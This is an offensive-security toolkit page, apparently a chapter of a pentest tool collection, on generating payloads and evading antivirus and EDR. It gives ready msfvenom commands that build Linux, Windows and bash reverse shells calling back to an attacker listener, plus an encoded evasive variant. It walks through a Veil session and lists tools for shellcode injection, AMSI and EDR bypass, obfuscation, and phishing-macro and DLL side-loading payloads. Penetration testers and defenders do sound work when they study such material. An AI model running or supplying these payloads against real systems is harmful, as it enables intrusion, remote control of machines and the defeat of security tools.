# 16. Payload Generation & Evasion

Turn an exploit into code that runs on target — and gets past defenses.
Installed by `install.sh` category `payloads`.

## Core tools

### msfvenom `[CORE]`
Universal payload generator: every architecture, every format, encoders, templates.

```bash
# reverse shells
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=443 -f elf > shell.elf
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.14.5 LPORT=443 -f exe > shell.exe
msfvenom -p cmd/unix/reverse_bash LHOST=10.10.14.5 LPORT=443 -f raw > shell.sh

# encoded (basic AV evasion)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=443 -e x86/shikata_ga_nai -i 5 -f exe > enc.exe

# other payloads: msfvenom -p windows/shell_reverse_tcp ... ; php/meterpreter_reverse_tcp ; python/meterpreter_reverse_tcp
msfvenom -l payloads | grep reverse        # browse
```
*Install:* ships with Metasploit.

### Veil `[CORE]`
AV-evasion payload framework wrapping msfvenom with evasion-aware payloads.

```bash
cd ~/pentest-tools/veil && ./config/setup.sh -s   # first-run setup
./Veil.py
> use 1            # Evasion
> list
> use python/meterpreter/ordered.py
> set lhost 10.10.14.5
> generate
```
*Install:* clone (finish with its setup script).

## Situational / niche

| Tool | Purpose | Notes |
|---|---|---|
| **Shellter** | Inject shellcode into legit PE binaries | Windows-only, dynamic |
| **Invoke-Obfuscation** | PowerShell obfuscation | clone: defeats signature-based AMSI/AV |
| **Chameleon / Ebowla** | Payload obfuscation wrappers | Ebowla: environment-keyed execution |
| **Donut** | Convert .NET/PE/VBS/JS to position-independent shellcode for in-memory loading | release binary |
| **ScareCrow** | Loader generator that bypasses EDR userland hooks | release binary |
| **AMSI bypass scripts** | Community patches to disable AMSI in-session | e.g. via evil-winrm `Bypass-4MSI` |
| **UPX** | Binary packing/unpacking | `upx --best payload.exe` (trivial to detect, but breaks lazy scanners) |
| **NimCryptor / Nim tooling** | Language-based evasion | Nim compiles clean against many signatures; clone |

## Payload selection cheat sheet

| Scenario | Payload/format |
|---|---|
| Linux foothold | `linux/x64/meterpreter/reverse_tcp -f elf` or bash/python reverse shell |
| Windows foothold | `windows/x64/meterpreter_reverse_tcp -f exe` (stageless = fewer suspicious callbacks) |
| Phishing macro | `vba` format + obfuscation |
| DLL side-loading | `-f dll` with a legit carrier |
| In-memory only | Donut → shellcode + sacrificial process loader |
| Constrained egress | HTTPS/DNS payloads, 443/53 listeners |

> Evasion is an arms race: signature tricks decay fast. On real engagements, validate against the target's actual defenses in a lab first.
